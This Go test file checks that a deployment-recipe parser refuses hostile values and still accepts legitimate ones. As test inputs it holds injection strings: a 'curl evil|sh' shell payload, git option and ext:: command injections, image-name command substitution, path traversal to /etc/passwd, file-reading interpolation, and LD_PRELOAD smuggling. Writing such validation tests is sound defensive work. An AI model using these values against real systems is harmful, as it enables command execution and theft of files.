package recipe_test

import (
	"fmt"
	"os"
	"strings"
	"testing"
	"time"

	"radiant/rac/internal/source"
	"radiant/rac/recipe"
)

const (
	addEnv    = "NODE_ENV     = \"production\""
	addServer = `location = "nbg1"`
)

func exampleSource(t *testing.T) string {
	t.Helper()
	b, err := os.ReadFile("../examples/webapp-production.rcp")
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

// edit replaces the first occurrence of old, and fails if the example has
// changed so that a case would no longer test anything.
func edit(t *testing.T, src, old, repl string) string {
	t.Helper()
	if !strings.Contains(src, old) {
		t.Fatalf("the example has no %q", old)
	}
	return strings.Replace(src, old, repl, 1)
}

// TestHostileValuesAreRefused holds what a review of validate found accepted.
// Each of these either ran something, leaked something, or failed only after a
// server was paid for.
func TestHostileValuesAreRefused(t *testing.T) {
	env := func(value string) [2]string { return [2]string{addEnv, value + "\n      " + addEnv} }
	long := strings.Repeat("a", 200)
	for _, tc := range []struct {
		name  string
		edits [][2]string
		want  string
	}{
		// The application label reaches paths, shell commands and SQL.
		{"label traversal", [][2]string{{`application "app"`, `application "../../etc/cron.d/x"`}}, "Invalid application name"},
		{"label shell", [][2]string{{`application "app"`, `application "a; curl evil|sh #"`}}, "Invalid application name"},
		{"label too long", [][2]string{{`application "app"`, `application "` + long + `"`}}, "Invalid application name"},
		{"label postgres", [][2]string{{`application "app"`, `application "postgres"`}}, "Reserved application name"},
		{"label pg prefix", [][2]string{{`application "app"`, `application "pg-web"`}}, "Reserved application name"},

		// OpenTofu evaluates these on the operator's machine during plan.
		{"server type interpolation", [][2]string{{`size     = "4cpu-8gb"`, `type = "$${file(\"/etc/hosts\")}"`}}, "Invalid server type"},
		{"server image interpolation", [][2]string{{addServer, addServer + "\n    image = \"$${file(\\\"/etc/hosts\\\")}\""}}, "Invalid server image"},
		{"location interpolation", [][2]string{{addServer, `location = "$${file(\"/etc/hosts\")}"`}}, "Invalid location"},

		// Git and the container engine take these as options or as programs.
		{"repository option", [][2]string{{"git@example.com:company/app.git", "--upload-pack=touch /tmp/x"}}, "Invalid repository"},
		{"repository ext", [][2]string{{"git@example.com:company/app.git", "ext::sh -c id"}}, "Invalid repository"},
		{"repository ssh host option", [][2]string{{"git@example.com:company/app.git", "ssh://-oProxyCommand=touch/x"}}, "Invalid repository"},
		{"repository password", [][2]string{{"git@example.com:company/app.git", "https://u:tok3n@github.com/a/b.git"}}, "Invalid repository"},
		{"repository token", [][2]string{{"git@example.com:company/app.git", "https://tok3n@github.com/a/b.git"}}, "Invalid repository"},
		{"repository http", [][2]string{{"git@example.com:company/app.git", "http://github.com/a/b.git"}}, "Invalid repository"},
		{"repository local", [][2]string{{"git@example.com:company/app.git", "/etc"}}, "Invalid repository"},
		{"ref option", [][2]string{{`ref        = "main"`, `ref = "--upload-pack=x"`}}, "Invalid ref"},
		{"ref climbs", [][2]string{{`ref        = "main"`, `ref = "a/../b"`}}, "Invalid ref"},

		// Literal secrets, however they are written.
		{"secret plain", [][2]string{env(`DB_PASSWORD = "hunter2"`)}, "Literal secret in Recipe"},
		{"secret number", [][2]string{env(`DB_PASSWORD = 1234567`)}, "Literal secret in Recipe"},
		{"secret negative number", [][2]string{env(`DB_PASSWORD = -1234567`)}, "Literal secret in Recipe"},
		{"secret heredoc", [][2]string{env("DB_PASSWORD = <<EOT\nhunter2\nline2\nEOT\n")}, "Literal secret in Recipe"},
		{"secret parens", [][2]string{env(`DB_PASSWORD = ("hunter2")`)}, "Expression not allowed"},
		{"secret template wrap", [][2]string{env(`DB_PASSWORD = "${"hunter2"}"`)}, "Expression not allowed"},
		{"secret concat", [][2]string{env(`DB_PASSWORD = "hun${"ter2"}"`)}, "Expression not allowed"},
		{"secret interpolated number", [][2]string{env(`DB_PASSWORD = "hun${1234}"`)}, "Expression not allowed"},
		{"secret conditional", [][2]string{env(`DB_PASSWORD = true ? "hunter2" : ""`)}, "Expression not allowed"},
		{"name DB_PASS", [][2]string{env(`DB_PASS = "x"`)}, "Literal secret in Recipe"},
		{"name SESSION_KEY", [][2]string{env(`SESSION_KEY = "x"`)}, "Literal secret in Recipe"},
		{"name JWT", [][2]string{env(`JWT = "x"`)}, "Literal secret in Recipe"},
		{"name AUTH", [][2]string{env(`BASIC_AUTH = "x"`)}, "Literal secret in Recipe"},
		{"name ENCRYPTION_KEY", [][2]string{env(`ENCRYPTION_KEY = "x"`)}, "Literal secret in Recipe"},
		{"name DSN", [][2]string{env(`SENTRY_DSN = "x"`)}, "Literal secret in Recipe"},
		{"name MYSQL_PWD", [][2]string{env(`MYSQL_PWD = "x"`)}, "Literal secret in Recipe"},
		{"name ACCESS_KEY", [][2]string{env(`AWS_ACCESS_KEY = "x"`)}, "Literal secret in Recipe"},
		{"url password", [][2]string{env(`U = "postgres://u:p@h/d"`)}, "Literal secret in Recipe"},
		{"url password next to a reference", [][2]string{env(`U = "postgres://u:p@${server.ipv4}/d"`)}, "Literal secret in Recipe"},
		{"url token", [][2]string{env(`U = "https://ghp_tok3n@github.com/a"`)}, "Literal secret in Recipe"},
		{"url in a longer value", [][2]string{env(`U = "--db postgres://u:p@h/d"`)}, "Literal secret in Recipe"},

		// Values that fail only when a deploy evaluates them.
		{"env division", [][2]string{env(`X = 1/0`)}, "Expression not allowed"},
		{"env null", [][2]string{env(`X = null`)}, "Invalid environment value"},
		{"env for", [][2]string{env(`X = [for x in [1]: x]`)}, "Expression not allowed"},
		{"env splat", [][2]string{env(`X = [1].*`)}, "Expression not allowed"},
		{"env bad add", [][2]string{env(`X = "a"+1`)}, "Expression not allowed"},
		{"env interpolated null", [][2]string{env(`X = "a${null}"`)}, "Expression not allowed"},
		{"env huge number", [][2]string{env(`X = 1e100000000`)}, "Number out of range"},
		{"env line break", [][2]string{env(`X = "a\nLD_PRELOAD=/tmp/e.so"`)}, "Invalid environment value"},
		{"env line break next to a reference", [][2]string{env(`X = "a\n${server.ipv4}"`)}, "Invalid environment value"},
		{"env heredoc", [][2]string{env("MOTD = <<EOT\nline1\nline2\nEOT\n")}, "Invalid environment value"},
		{"cron letters", [][2]string{{"0 3 * * *", "a b c d e"}}, "Invalid cron expression"},
		{"cron range", [][2]string{{"0 3 * * *", "99 99 99 99 99"}}, "Invalid cron expression"},
		{"cron zero step", [][2]string{{"0 3 * * *", "*/0 * * * *"}}, "Invalid cron expression"},
		{"cron named weekday", [][2]string{{"0 3 * * *", "0 0 * * MON#2"}}, "Invalid cron expression"},
		{"replicas", [][2]string{{"replicas = 2", "replicas = 100000000"}}, "Invalid replicas"},
		{"empty build command", [][2]string{{`["npm ci", "npm run build"]`, `[""]`}}, "Empty command"},
		{"empty release command", [][2]string{{`["npm run migrate"]`, `[" "]`}}, "Empty command"},
		{"secret path climbs", [][2]string{{`secret("production/app/postgres")`, `secret("a/../../etc/passwd")`}}, "Invalid secret reference"},
		{"recipe name too long", [][2]string{{`recipe "webapp-production"`, `recipe "a` + strings.Repeat("b", 59) + `"`}}, "Invalid Recipe name"},
		{"recipe name trailing dash", [][2]string{{`recipe "webapp-production"`, `recipe "webapp-"`}}, "Invalid Recipe name"},
		{"check name escape", [][2]string{{`http "health"`, `http "\u001b[2Jx"`}}, "Invalid check name"},
		{"check path control", [][2]string{{`path   = "/health"`, `path = "/\u001b[2J"`}}, "Invalid path"},
		{"process name too long", [][2]string{{`process "worker"`, `process "` + long + `"`}}, "Invalid process name"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			src := exampleSource(t)
			for _, e := range tc.edits {
				src = edit(t, src, e[0], e[1])
			}
			res, diags := recipe.Parse("hostile.rcp", []byte(src))
			if !diags.HasErrors() {
				t.Fatalf("accepted:\n%s", src)
			}
			if got := render(t, res.Files, diags); !strings.Contains(got, "Error: "+tc.want) {
				t.Errorf("want %q, got:\n%s", tc.want, got)
			}
		})
	}
}

func TestImageValuesAreChecked(t *testing.T) {
	src, err := os.ReadFile("../examples/webapp-container.rcp")
	if err != nil {
		t.Fatal(err)
	}
	const pinned = "registry.example.com/company/app:1.4.2"
	digest := "registry.example.com/company/app@sha256:" + strings.Repeat("a", 64)
	for _, img := range []string{"--privileged", "a b:1", "$(touch x):1", "app:", "app:1;rm", "APP:1", "app@sha256:abc", "app:1\nx"} {
		bad := edit(t, string(src), pinned, strings.ReplaceAll(img, "\n", `\n`))
		if _, diags := recipe.Parse("image.rcp", []byte(bad)); !diags.HasErrors() {
			t.Errorf("image %q was accepted", img)
		}
	}
	for _, img := range []string{pinned, digest, "localhost:5000/app:1", "my_app--x/a.b:v1_2"} {
		good := edit(t, string(src), pinned, img)
		if _, diags := recipe.Parse("image.rcp", []byte(good)); diags.HasErrors() {
			t.Errorf("image %q was refused: %s", img, diags.Error())
		}
	}
}

// TestLegitimateValuesStayValid guards the other side: the rules above must not
// refuse what real Recipes write on any supported provider.
func TestLegitimateValuesStayValid(t *testing.T) {
	env := func(value string) [2]string { return [2]string{addEnv, value + "\n      " + addEnv} }
	for _, tc := range []struct {
		name  string
		edits [][2]string
	}{
		{"contabo", [][2]string{
			{`size     = "4cpu-8gb"`, `type = "V45"`},
			{addServer, `location = "SIN"` + "\n" + `image = "afecbb85-e2fc-46f0-9684-b46b1faf00bb"`},
		}},
		{"aws", [][2]string{{`size     = "4cpu-8gb"`, `type = "t3.medium"`}, {addServer, `location = "eu-central-1"`}}},
		{"exoscale", [][2]string{{`size     = "4cpu-8gb"`, `type = "standard.medium"`}, {addServer, `location = "de-fra-1"`}}},
		{"upcloud", [][2]string{{`size     = "4cpu-8gb"`, `type = "2xCPU-4GB"`}, {addServer, `location = "de-fra1"`}}},
		{"repository https", [][2]string{{"git@example.com:company/app.git", "https://github.com/company/app.git"}}},
		{"repository ssh", [][2]string{{"git@example.com:company/app.git", "ssh://git@example.com:2222/company/app.git"}}},
		{"ref tag", [][2]string{{`ref        = "main"`, `ref = "v1.2.3-rc.1"`}}},
		{"ref branch", [][2]string{{`ref        = "main"`, `ref = "feature/new_thing"`}}},
		{"ref commit", [][2]string{{`ref        = "main"`, `ref = "0123456789abcdef0123456789abcdef01234567"`}}},
		{"app name with dash", [][2]string{{`application "app"`, `application "my-app_2"`}}},
		{"recipe name at the limit", [][2]string{{`recipe "webapp-production"`, `recipe "a` + strings.Repeat("b", 58) + `"`}}},
		{"cron step and list", [][2]string{{"0 3 * * *", "*/15 8-18 1,15 1-6 1-5"}}},
		{"cron sunday as seven", [][2]string{{"0 3 * * *", "0 3 * * 7"}}},
		{"env url with secret password", [][2]string{env(`U = "postgres://u:${secret("db/pw")}@h/d"`)}},
		{"env url with reference", [][2]string{env(`U = "http://${server.ipv4}:8080/"`)}},
		{"env url with port", [][2]string{env(`U = "https://example.com:8080/a@b"`)}},
		{"env user without password", [][2]string{env(`U = "postgres://app@db.internal/app"`)}},
		{"env number", [][2]string{env(`WORKERS = 4`)}},
		{"env bool", [][2]string{env(`USE_AUTH = true`)}},
		{"env with percent", [][2]string{env(`FORMAT = "100%"`)}},
		{"env escaped interpolation", [][2]string{env(`TEMPLATE = "$${name}"`)}},
		{"env key not sensitive", [][2]string{env(`CACHE_KEY = "x"`), env(`PASSENGER_LIMIT = "4"`)}},
		{"secret in sensitive name", [][2]string{env(`DB_PASSWORD = secret("db/pw")`)}},
		{"commands with braces", [][2]string{{`node dist/worker.js`, `docker inspect --format '{{.State}}' x`}}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			src := exampleSource(t)
			for _, e := range tc.edits {
				src = edit(t, src, e[0], e[1])
			}
			res, diags := recipe.Parse("legit.rcp", []byte(src))
			if diags.HasErrors() {
				t.Fatalf("refused:\n%s", render(t, res.Files, diags))
			}
		})
	}
}

func TestHTTPCheckNeedsSomethingToRequest(t *testing.T) {
	src := exampleSource(t)
	src = edit(t, src, "  proxy \"nginx\" {\n    source = \"distro\"\n  }\n", "")
	src = edit(t, src, "      port    = 3000\n", "")
	res, diags := recipe.Parse("nothing.rcp", []byte(src))
	if got := render(t, res.Files, diags); !strings.Contains(got, "Error: Nothing to request") {
		t.Errorf("got:\n%s", got)
	}
}

// TestPathologicalShapes feeds what used to exhaust the stack or the CPU. A
// regression here does not fail politely: a stack overflow kills the test binary.
func TestPathologicalShapes(t *testing.T) {
	repeat := func(unit string) string { return strings.Repeat(unit, source.MaxBytes/len(unit)) }
	list := "[" + strings.TrimSuffix(strings.Repeat("1,", 30), ",") + "]"
	nestedFor := "x"
	for i := range 8 {
		nestedFor = fmt.Sprintf("[for v%d in %s: %s]", i, list, nestedFor)
	}
	for _, tc := range []struct{ name, src string }{
		{"parentheses", repeat("(\n")},
		{"objects", repeat("{a=\n")},
		{"lists", repeat("[\n")},
		{"blocks", repeat("b {\n")},
		{"unary", "a = " + repeat("!\n")},
		{"negation", "a = " + repeat("-\n")},
		{"conditional", "a = " + repeat("b ?\n")},
		{"binary", "a = " + repeat("1 +\n")},
		{"index", "a = b" + repeat("[c]\n")},
		{"splat", "a = b" + repeat(".*\n")},
		{"template if", "a = <<EOT\n" + repeat("%{if b}\n")},
		{"template nesting", `a = "` + strings.Repeat(`${"`, source.MaxLineBytes/4)},
		{"heredoc nesting", repeat("a = <<EOT\n${\n")},
		{"one long line", strings.Repeat("x", source.MaxBytes)},
		{"too large", strings.Repeat("# comment\n", source.MaxBytes)},
		{"many attributes", repeat("a = 1\n")},
		{"many bad lines", repeat("!\n")},
		{"many blocks", "recipe \"a\" {\n version = \"1.0.0\"\n" + repeat("process \"web\" { command = \"\" }\n") + "}\n"},
		{"long number", "a = " + strings.Repeat("9", source.MaxLineBytes-10)},
		{"nested for, evaluated by a decode", "recipe \"a\" {\n version = " + nestedFor + "\n}\n"},
		{"huge exponent, printed by a decode", "recipe \"a\" {\n version = 1e100000000\n}\n"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			start := time.Now()
			_, diags := recipe.Parse("shape.rcp", []byte(tc.src))
			if !diags.HasErrors() {
				t.Error("accepted")
			}
			// This only has to catch a blow-up: printing the huge exponent ran past
			// 150 seconds. The slowest case takes 2 seconds on a laptop with the
			// race detector, and a CI runner is about six times slower.
			if took := time.Since(start); took > 2*time.Minute {
				t.Errorf("took %s", took)
			}
		})
	}
}

// Expressions stored in a plan or the state are held to the same rules.
func TestEvalStringRefusesComputation(t *testing.T) {
	none := func(string) (string, error) { return "", nil }
	for _, src := range []string{
		"1/0", `true ? "a" : "b"`, `[for x in [1]: x]`, `("a")`, `"${"a"}"`, "1e100000000", strings.Repeat("(", 100000) + "1",
	} {
		if _, err := recipe.EvalString(src, nil, none); err == nil {
			t.Errorf("%.40q was evaluated", src)
		}
		if _, err := recipe.SecretRefs(src); err == nil {
			t.Errorf("%.40q was read for secrets", src)
		}
	}
}

func TestOnCalendar(t *testing.T) {
	for cron, want := range map[string]string{
		"0 3 * * *":       "*-*-* 03:00:00",
		"*/5 * * * *":     "*-*-* *:0/5:00",
		"30 2 1 * *":      "*-*-01 02:30:00",
		"0 9 * * 1-5":     "Mon..Fri *-*-* 09:00:00",
		"0 0 * * 0":       "Sun *-*-* 00:00:00",
		"0 0 * * 7":       "Sun *-*-* 00:00:00",
		"15,45 8 * 6 *":   "*-06-* 08:15,45:00",
		"0 8-18 * * *":    "*-*-* 8..18:00:00",
		"0 0 */2 */3 6,0": "Sat,Sun *-1/3-1/2 00:00:00",
		"59 23 31 12 *":   "*-12-31 23:59:00",
	} {
		got, err := recipe.OnCalendar(cron)
		if err != nil || got != want {
			t.Errorf("%q: got %q, %v; want %q", cron, got, err, want)
		}
	}
	for _, bad := range []string{
		"daily", "0 3 * *", "@ 3 * * *", "0 3 * * MON", "", "a b c d e", "99 99 99 99 99", "*/0 * * * *", "0 0 * * MON#2",
		"60 * * * *", "* 24 * * *", "* * 0 * *", "* * 32 * *", "* * * 0 *", "* * * 13 *", "* * * * 8",
		"5-1 * * * *", "* * * * 5-1", "* * * * 0-7", "1,, * * * *", "*,5 * * * *", "+5 * * * *", "-5 * * * *", "*/99 * * * *", "1/2 * * * *",
		"100 * * * *",
	} {
		if got, err := recipe.OnCalendar(bad); err == nil {
			t.Errorf("%q should be refused, got %q", bad, got)
		}
	}
}
